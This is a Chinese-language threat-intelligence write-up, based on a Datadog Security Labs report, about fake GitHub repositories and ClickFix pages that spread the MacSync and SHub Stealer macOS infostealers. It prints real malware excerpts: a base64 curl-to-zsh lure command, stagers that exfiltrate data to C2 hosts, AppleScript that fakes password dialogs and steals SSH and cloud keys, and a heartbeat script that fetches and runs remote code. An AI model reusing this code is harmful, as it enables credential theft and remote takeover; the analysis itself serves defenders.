# [事件] Datadog安全实验室披露假GitHub仓库ClickFix（2026-02）：仿冒科技公司投递MacSync与SHub Stealer v2.0远控链

* **攻击类型**：品牌仿冒钓鱼仓库（Fake GitHub Repositories）+ ClickFix 终端命令社工诱导（Copy/Paste Terminal Execution）+ 多阶段 macOS 窃密木马（Infostealer）与持久化远程控制（RAT / Heartbeat C2）
* **活跃时间与地区**：2025 年 9 月起出现同类 GitHub ClickFix 活动模式（MacSync 前身 `Mac.c` 公开出现于 2025 年 4 月），Datadog Security Labs 于 2026 年 2 月披露并评估本战役仍在持续活跃且向 Windows 扩展 · 全球范围（主要针对使用知名科技公司桌面应用的 macOS 研发人员、云/加密资产用户及企业办公终端；木马内置检测逻辑排除俄语输入法环境） · 披露指标：捕获至少 5 组仿冒应用 GitHub 仓库、7 个关联攻击者 GitHub 账号、4 个 GitHub Pages 中转页及 5 个 ClickFix 落地域名，以及全功能升级版 `SHub Stealer v2.0`（支持 10 次密码重试校验、60 秒持久化心跳及远控命令执行）
* **涉事软件与样本**：
  * **仿冒应用与虚假 GitHub 仓库**：`github.com/Datadog-Desktop-App`（仿冒「Datadog Desktop App」，Datadog 明确表示并无该桌面应用）、`github.com/Atera-Mac/.github`、`github.com/3Commas-App/.github`、`github.com/app-deploy-inst/.github`、`github.com/Quadency-Pro`；诱骗下载伪装名包含 `GitHub-AppInstaller`、`GitHubApplicationSetup.dmg`
  * **关联攻击者 GitHub 账号**：`bubblegum42poptart`（`vlsgtric39151b@hotmail.com`）、`tvoymishka30kintus`（`briandaem3440@hotmail.com`）、`woodoo32stoke`（`soocalicutt2358801@gmail.com`）、`duckysisaryoku`（`mayleeneslyn7391@outlook.com`）、`blackkillerbunch7`（`esztersa7536@hotmail.com`）、`duckymotby82`、`fulos5`
  * **中转页、短链与 ClickFix 落地域名**：GitHub Pages 中转页 `git-tool-install.github[.]io`、`io-app-git.github[.]io`、`quadency-pro.github[.]io`、`3commas-app.github[.]io`；条件跳转短链 `pmacos.onelink[.]me/m5yY/q5vbjgvh`（macOS）、`pwin.onelink[.]me/zmFc/dt38769z`（Windows）；访客遥测回传端点 `script.google[.]com/macros/s/AKfycbwip_VgPEumBXeWuX_OEX6huIMHfPXidiweHpHR-fGUQIqpcR-mAMAHC1JCUQyJne3n0Q/exec`；ClickFix 落地域名 `drmcdermottmd[.]com`、`hci-outdoors[.]com`、`warboardgame[.]com`（Windows ZIP 下载页）、`tiptopmarine[.]com`、`skpwresorts[.]com`（含 `/scripts/sendP.php` 统计接口）
  * **恶意家族与 SHA-256 哈希**：MacSync（Version `1.1.2_release (x64_86 & ARM)`，Build Tag `Alves`，前身 `Mac.c`）、`SHub Stealer v2.0`（SHA-256：`9191101893e419eac4be02d416e4eed405ba2055441f36e564f09c19cb26271c`）
  * **C2 基础设施与端点**：主控域名 `imper-strlk5[.]com`、`securityfenceandwelding[.]com`、`stobminipinporl[.]com`、`mini-zmoto[.]com`、`mubasokurso[.]com`；C2 接口 `/loader.sh?build={BUILD_ID}`、`/payload.applescript?build={BUILD_ID}`、`/curl/{BUILD_ID}`、`/dynamic?txd=<token>`、`/gate`（数据外传）、`/api/bot/heartbeat`（持久化心跳）、`/exodus-asar`、`/atomic-asar`、`/ledger-asar`、`/ledgerlive-asar`、`/trezor-asar`（加密钱包应用替换包）
  * **假系统授权提示与持久化路径**：伪装 `System Preferences`（`LockedIcon.icns`）系统密码弹窗；持久化伪装路径 `~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate` 与 `~/Library/LaunchAgents/com.google.keystone.agent.plist`；临时打包与远控脚本 `/tmp/osalogging.zip`、`/tmp/shub_log.zip`、`/tmp/shub_*`、`/tmp/.c.sh`、`/tmp/exodus_asar.zip`、`/tmp/atomic_asar.zip`、`/tmp/ledger_asar.zip`、`/tmp/ledger_live_asar.zip`、`/tmp/trezor_asar.zip`、`/tmp/app.asar`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒科技品牌 GitHub 仓库与多跳平台分流

* **行为序列与强迫交互**：
  1. 攻击者通过批量注册的 GitHub 账号创建高仿知名软件与加密交易工具的虚假仓库（如 `github.com/Datadog-Desktop-App`、`github.com/Atera-Mac/.github`、`github.com/3Commas-App/.github`、`github.com/app-deploy-inst/.github`、`github.com/Quadency-Pro`），并借助 SEO 优化使恶意链接在搜索结果中靠前呈现。
  2. 这些仓库内并无所宣称的桌面应用源码，仅包含一个附带下载链接的 README 页面。
  3. 受害者点击 README 中的下载链接后，被跳转至托管在 GitHub Pages 的中间阶段页面（如 `git-tool-install.github[.]io`、`io-app-git.github[.]io`、`quadency-pro.github[.]io`、`3commas-app.github[.]io`）。该页面高度仿造 GitHub 界面，内置加载进度条和提交记录图（commit graph）动画以维持可信度。
  4. 中间页内嵌的 JavaScript 在后台收集受害者的 IP 地址、地理位置、User-Agent、来源页（referrer）及活动 `offer` 标识，将其发送至 Google Apps Script 端点进行归因追踪；同时检测操作系统类型，200 毫秒后将非目标平台（iOS、Android、Linux 等）重定向至正常的 `https://github.com/pricing`，而将 Windows 用户跳转至 `pwin.onelink[.]me/zmFc/dt38769z`（通向 `warboardgame[.]com` 等 Windows ZIP 下载页），将 macOS 用户跳转至 `pmacos.onelink[.]me/m5yY/q5vbjgvh`，最终落地到携带 `offer` 与 `shortlink` 追踪参数的 macOS ClickFix 页面。
* **真实诱骗原话 / 界面文案**：

> **【虚假 GitHub 仓库主题与伪造安装包名称】**
> * `"Datadog Desktop App"`（“Datadog 桌面应用”——实际上 Datadog 并未提供该桌面客户端）
> * `"GitHub-AppInstaller: https://dl.github.com/drive-file-stream/GitHubApplicationSetup.dmg"`（“GitHub 应用安装器：https://dl.github.com/drive-file-stream/GitHubApplicationSetup.dmg”——在终端命令开头打印的虚假下载提示）

#### 阶段 2：GitHub 风格 ClickFix 页面诱导手动粘贴执行终端命令

* **行为序列与强迫交互**：
  1. macOS 受害者被重定向至高仿 GitHub 视觉风格的 ClickFix 落地页（部署于 `drmcdermottmd[.]com`、`hci-outdoors[.]com`、`tiptopmarine[.]com`、`skpwresorts[.]com` 等域名）。
  2. 页面将恶意终端指令包装为正常的软件“安装（installation）”或“验证/修复（verification / fix）”步骤，诱导用户点击复制按钮（Copy Button）将单行命令写入剪贴板，并自行打开 macOS `Terminal` 粘贴执行，从而绕过浏览器下载与 Gatekeeper 隔离检查。
  3. 用户点击复制按钮或下载链接的瞬间，页面内嵌的统计脚本（`sendStatistics`）通过 `navigator.sendBeacon` 向 `/scripts/sendP.php` 回传来源域名、页面名（如 `salt-engine`）及触发动作类型（`Copy Button` 或 `Download Links`），且通过 `localStorage` 限制同一域名每天仅上报一次，以评估各仿冒仓库的转化率。此前该页面下方也曾附带动态提供 `.dmg` 文件的下载按钮（发布分析时已在 HTML 中被注释关闭）。
  4. 复制到剪贴板的命令首先打印虚假的 `GitHub-AppInstaller` URL 掩人耳目，随后将一段 Base64 编码的 URL（解码后为 `https://imper-strlk5[.]com/loader.sh?build=c6a3ea123d90d31579ebbd3031a50ad1`）通过 `curl -s` 拉取并直接管道送入 `zsh` 无落地执行。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * ClickFix 落地页延续 GitHub 界面风格，将终端命令伪装成软件“安装（"installation"）”或“验证/修复（"verification" or "fix"）”流程，指示受害者复制并在终端中粘贴运行。
>
> **【剪贴板真实注入的伪装命令】**
> * `echo "GitHub-AppInstaller: https://dl.github.com/drive-file-stream/GitHubApplicationSetup.dmg" && curl -s $(echo 'aHR0cHM6Ly9pbXBlci1zdHJsazUuY29tL2xvYWRlci5zaD9idWlsZD1jNmEzZWExMjNkOTBkMzE1NzllYmJkMzAzMWE1MGFkMQ==' | base64 -d) | zsh`

#### 阶段 3：无落地加载与动态环境校验，弹窗诱骗输入系统开机密码

* **行为序列与强迫交互**：
  1. **Stager 1 / Stager 2 无落地投递与环境排重**：早期变种下载经 Base64 编码与 `gunzip` 压缩的 shell 加载器，硬编码了 C2 域名、`token` 与 `api_key`（用于防研究者扫描噪声及按构建 ID 追踪）。加载器不向磁盘写入独立脚本文件，而是携带 `api-key` 请求 `http://$domain/dynamic?txd=$token` 并将响应直接管道送入 `osascript`（AppleScript 解释器）在内存中执行。后期 Stager 2 在执行前增加了区域排斥检查：读取 `~/Library/Preferences/com.apple.HIToolbox.plist` 中的 `AppleEnabledInputSources`，若检测到 `russian`（俄语输入法）则直接退出。
  2. **MacSync 单次盲收密码弹窗**：早期投递的 MacSync（Version `1.1.2_release`，由 2025 年 4 月出现的 `Mac.c` 演变而来）通过 `osascript` 弹出伪装成“System Preferences（系统偏好设置）”的输入框，声称需要“Required Application Helper”权限，诱导用户输入 macOS 登录密码（无本地校验，仅 150 秒超时）。
  3. **SHub Stealer v2.0 真实校验与 10 次强迫重试弹窗**：升级版 `SHub Stealer v2.0` 的 `getpwd` 例程使用系统原生锁图标 `LockedIcon.icns` 与标题 `"System Preferences"` 提升欺骗性，并将用户输入的密码即时传入 `dscl . authonly <username> <password>` 调用 macOS 目录服务进行真伪验证：
     - 若密码错误，则将错误尝试记录至 `invalid_passwords.txt`，并弹出递进式错误提示框强迫用户重试，最多循环 10 次（`maxAttempts = 10`）。
     - 若密码正确，则向暂存目录写入 `VALID: <password>`；若连续 10 次仍未拿到有效密码，则记录 `NO_VALID_PASSWORD_AFTER_10_ATTEMPTS` 后继续执行后续窃密流程。
* **真实诱骗原话 / 界面文案**：

> **【MacSync 伪造系统偏好设置密码弹窗】**
> * Title: `"System Preferences"`（标题：“系统偏好设置”）
> * Prompt: `"Required Application Helper. Please enter password for continue."`（提示：“需要应用辅助程序。请输入密码以继续。”）
> * Button: `"Continue"`（按钮：“继续”）
>
> **【SHub Stealer v2.0 密码校验失败递进重试弹窗】**
> * Title: `"System Preferences"`（标题：“系统偏好设置”，配系统原生 `LockedIcon.icns` 图标）
> * Retry Error Text: `"Incorrect password… (n/10)"`（错误提示：“密码不正确……（第 n/10 次）”）

#### 阶段 4：系统指纹、开发凭据、企业文档与桌面/浏览器钱包全面收割

* **行为序列与强迫交互**：
  1. **MacSync 开发者与系统资产窃密**：
     - 在脚本头部由服务端动态注入受害者外网 IP、构建标签（`Build Tag: Alves`）、用户名、捕获到的密码以及 `system_profiler SPSoftwareDataType SPHardwareDataType SPDisplaysDataType` 硬件系统信息写入 `info`。
     - 重点执行 `CloudKeys` 例程，直接复制开发者与云凭证目录：`~/.ssh`、`~/.aws`、`~/.kube`，以及 `~/.zshrc`、`~/.zsh_history`、`~/.bash_history`、`~/.gitconfig`。
     - 递归搜刮常见扩展名文件：`pdf`、`docx`、`doc`、`wallet`、`key`、`keys`、`db`、`txt`、`seed`、`rtf`、`kdbx`、`pem`、`ovpn`。
     - 窃取 Safari、Firefox 系与 Chromium 系浏览器 Cookie、凭证、网页数据，以及 VPN（如 NordVPN）、密码管理器（KeePass、Dashlane 等）和加密货币钱包扩展数据，并复制 Apple Notes 数据库（`~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite` 及 `-shm`、`-wal`）。
     - 检测 `/Applications` 下是否安装加密货币钱包应用（如 Ledger / Ledger Live 等），若存在则从 `securityfenceandwelding[.]com` 下载对应替身 ZIP（如 `/exodus-asar`、`/atomic-asar`、`/ledger-asar`、`/ledgerlive-asar`、`/trezor-asar`），覆盖替换应用内部资源（`app.asar`）并强制重新签名（re-sign）被篡改的钱包应用。
  2. **SHub Stealer v2.0 精细化企业文档与钱包数据收割**：
     - `Filegrabber()` 不再显式复制 `~/.ssh`、`~/.aws`、`~/.kube`，而是扩大企业办公文件范围，新增 `csv`、`xls`、`xlsx`、`json`、`rdp`，且限定仅在 `Desktop`、`Documents`、`Downloads` 搜索（深度 `-maxdepth 2`、单文件上限 `-size -5M`、每类扩展名最多取 `head -20`）以压低外传流量并规避安全告警；同时包含 Safari Cookie/历史/自动填充、Apple Notes 数据库、Chrome 历史与 Firefox `places.sqlite`/WAL。
     - 通过 `GrabFolderLimit` 调用 `/usr/bin/mdls -name kMDItemFSSize` 控制文件夹抓取总体积不超过 100 MB，并配置缓存排除列表（跳过 `Cache`、`Code Cache`、`Partitions`、`Previews` 等目录）。
     - 覆盖海量桌面钱包（Exodus、Electrum 变体、Atomic、Guarda、Coinomi、Sparrow、Wasabi、Armory、Dash、Trust、Zengo、Ledger 变体、Trezor Suite 等）。
     - 通过 `ChromiumWallets()` 依据大表逐钱包精确匹配 3 个存储标志，分别收集对应的 `Local Extension Settings/<walletID>/`、`Sync Extension Settings/<walletID>/` 以及含 `<walletID>` 的 `IndexedDB` 条目。
  3. **打包外传与痕迹清理**：MacSync 由 Stager 将 `/tmp/osalogging.zip` 通过 POST 上传至 `http://$domain/gate`（携带 `buildtxd` 与 `api-key`）后执行 `rm -f /tmp/osalogging.zip`；SHub v2.0 使用 macOS 原生 `ditto -c -k --sequesterRsrc` 打包并积极清理 `/tmp/shub_log.zip`、`/tmp/shub_*` 及临时脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的额外交互话术（后台静默采集与替身签名）。

#### 阶段 5：SHub Stealer v2.0 伪装 Google 更新建立持久化心跳与远程命令执行

* **行为序列与强迫交互**：
  1. 不同于传统 macOS 窃密木马“偷完即走”的短期模式，SHub Stealer v2.0 在用户目录 `~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate` 写入一个 Base64 编码后解码执行的持久化 shell 脚本。
  2. 同时在 `~/Library/LaunchAgents/com.google.keystone.agent.plist` 注册用户级 LaunchAgent 自启动项，配置 `<key>StartInterval</key><integer>60</integer>`，每 60 秒唤醒一次。
  3. 每次唤醒后，脚本采集硬件 UUID（`ioreg -d2 -c IOPlatformExpertDevice` 提取 `IOPlatformUUID` 作为 `bot_id`）、硬编码 `BUILD_ID`、主机名（`hostname`）、通过 `https://api.ipify.org` 获取的外网 IP 及系统版本（`sw_vers -productVersion`），以 JSON 格式 POST 至 `https://imper-strlk5[.]com/api/bot/heartbeat`。
  4. 若 C2 返回 JSON 中包含 `code` 字段，脚本将其 Base64 解码并写入 `/tmp/.c.sh`，赋予执行权限运行后立即 `rm -f /tmp/.c.sh` 删除痕迹，从而实现长期驻留与按需下发二次载荷、更新窃密模块或内网侦察。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（通过伪装 `GoogleUpdate.app` 与 `com.google.keystone.agent.plist` 命名实施系统列表混淆）。

---

### 真实样本静态逆向与代码对抗特征

* **中间页 OS 分流与访客遥测外传 JS（GitHub Pages 阶段）**：
  ```javascript
  const DEST = {
    windows: "https://pwin.onelink[.]me/zmFc/dt38769z",
    macos: "https://pmacos.onelink[.]me/m5yY/q5vbjgvh",
    ios: "https://github.com/pricing",
    android: "https://github.com/pricing",
    linux: "https://github.com/pricing",
    other: "https://github.com/pricing"
  };

  const APP_URL = "https://script.google[.]com/macros/s/AKfycbwip_VgPEumBXeWuX_OEX6huIMHfPXidiweHpHR-fGUQIqpcR-mAMAHC1JCUQyJne3n0Q/exec";
  const REDIRECT_DELAY_MS = 200;
  ```
* **ClickFix 页面复制事件归因统计脚本（`/scripts/sendP.php`）**：
  ```javascript
  function sendStatistics(domain, type) {
    const storageKey = `stats_sent_${domain}`;
    const today = new Date().toDateString();
    const lastSent = localStorage.getItem(storageKey);
    if (lastSent === today) {
      return;
    }
    const payload = { domain, url: getFileName(), type };
    const body = JSON.stringify(payload);
    const beaconSupported = typeof navigator !== "undefined" && typeof navigator.sendBeacon === "function";
    if (beaconSupported) {
      const blob = new Blob([body], { type: "application/json" });
      const queued = navigator.sendBeacon("/scripts/sendP.php", blob);
      if (queued) {
        localStorage.setItem(storageKey, today);
        return;
      }
    }
  }
  ```
* **Stager 1 无落地 `curl | osascript` 与 `/gate` 外传及 Stager 2 俄语环境规避**：
  ```bash
  local domain="securityfenceandwelding[.]com"
  local token="79fbe2e4cccedda99204eeeeab1f4cb93ff81c1d08f2f28dfb1db80c187e1d43"
  local api_key="5190ef1733183a0dc63fb623357f56d6"

  curl -k -s --max-time 30 \
    -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36" \
    -H "api-key: $api_key" \
    "http://$domain/dynamic?txd=$token" | osascript

  curl -k -X POST \
    -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36" \
    -H "api-key: $api_key" \
    -H "cl: 0" \
    --max-time 300 \
    -F "file=@/tmp/osalogging.zip" \
    -F "buildtxd=$token" \
    "http://$domain/gate"

  rm -f /tmp/osalogging.zip
  ```
  ```bash
  if defaults read ~/Library/Preferences/com.apple.HIToolbox.plist AppleEnabledInputSources 2>/dev/null | grep -qi russian; then
    exit 0;
  fi
  ```
* **MacSync AppleScript 关键窃密模块（密码弹窗、云/SSH 凭据与 Apple Notes）**：
  ```applescript
  set result to display dialog "Required Application Helper. Please enter password for continue." default answer "" with icon imagePath buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer

  set extensionsList to {"pdf", "docx", "doc", "wallet", "key", "keys", "db", "txt", "seed", "rtf", "kdbx", "pem", "ovpn"}

  on CloudKeys(writemind)
      try
          do shell script "cp -r ~/.ssh " & quoted form of (POSIX path of writemind)
      end try
      try
          do shell script "cp -r ~/.aws " & quoted form of (POSIX path of writemind)
      end try
      try
          do shell script "cp -r ~/.kube " & quoted form of (POSIX path of writemind)
      end try
  end CloudKeys

  readwrite(profile & "/.zshrc", writemind & "Profile/.zshrc")
  readwrite(profile & "/.zsh_history", writemind & "Profile/.zsh_history")
  readwrite(profile & "/.bash_history", writemind & "Profile/.bash_history")
  readwrite(profile & "/.gitconfig", writemind & "Profile/.gitconfig")

  try
      readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite", writemind & "Notes/NoteStore.sqlite")
      readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite-shm", writemind & "Notes/NoteStore.sqlite-shm")
      readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite-wal", writemind & "Notes/NoteStore.sqlite-wal")
  end try
  ```
* **SHub Stealer v2.0 真实密码校验、体积受限采集与伪装 GoogleUpdate 持久化心跳**：
  ```applescript
  set result to display dialog dialogMsg ... with title "System Preferences" with hidden answer
  ...
  set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
  ```
  ```applescript
  set fsz to (do shell script "/usr/bin/mdls -name kMDItemFSSize -raw " & theItem)
  ...
  if bankSize < 100 * 1024 * 1024 then
      readwrite(itemPath, savePath)
  end if

  set extensionsList to {"pdf", "docx", "doc", "wallet", "key", "keys", "db", "txt", "seed", "rtf", "kdbx", "pem", "ovpn", "csv", "xls", "xlsx", "json", "rdp"}
  ```
  ```applescript
  set persistDir to (POSIX path of (path to home folder)) & "Library/Application Support/Google/"
  set appDir to persistDir & "GoogleUpdate.app/Contents/MacOS/"
  set plistDir to (POSIX path of (path to home folder)) & "Library/LaunchAgents/"
  do shell script "mkdir -p " & quoted form of appDir
  do shell script "mkdir -p " & quoted form of plistDir
  set scriptPath to appDir & "GoogleUpdate"
  set plistPath to plistDir & "com.google.keystone.agent.plist"
  ```
  ```bash
  #!/bin/bash
  GATE_URL="https://imper-strlk5[.]com"
  BOT_ID=$(ioreg -d2 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}')
  BUILD_ID="948be3ba885ea945acc4f42867be0298b5285ce245b6c787d56a3b798c40a236"
  HOSTNAME=$(hostname)
  IP=$(curl -s https://api.ipify.org 2>/dev/null || echo unknown)
  OS_VER=$(sw_vers -productVersion)
  RESP=$(curl -s -X POST "$GATE_URL/api/bot/heartbeat" \
    -H "Content-Type: application/json" \
    -d '{"bot_id":"'"$BOT_ID"'","build_id":"'"$BUILD_ID"'","hostname":"'"$HOSTNAME"'","ip":"'"$IP"'","os_version":"'"$OS_VER"'"}')
  CODE=$(echo "$RESP" | sed -n 's/.*"code":"\([^"]*\)".*/\1/p')
  if [ -n "$CODE" ]; then
    echo "$CODE" | base64 -d > /tmp/.c.sh && chmod +x /tmp/.c.sh && /tmp/.c.sh;
    rm -f /tmp/.c.sh
  fi
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Tech impersonators: ClickFix and MacOS infostealers - Datadog Security Labs](https://securitylabs.datadoghq.com/articles/tech-impersonators-clickfix-and-macos-infostealers)
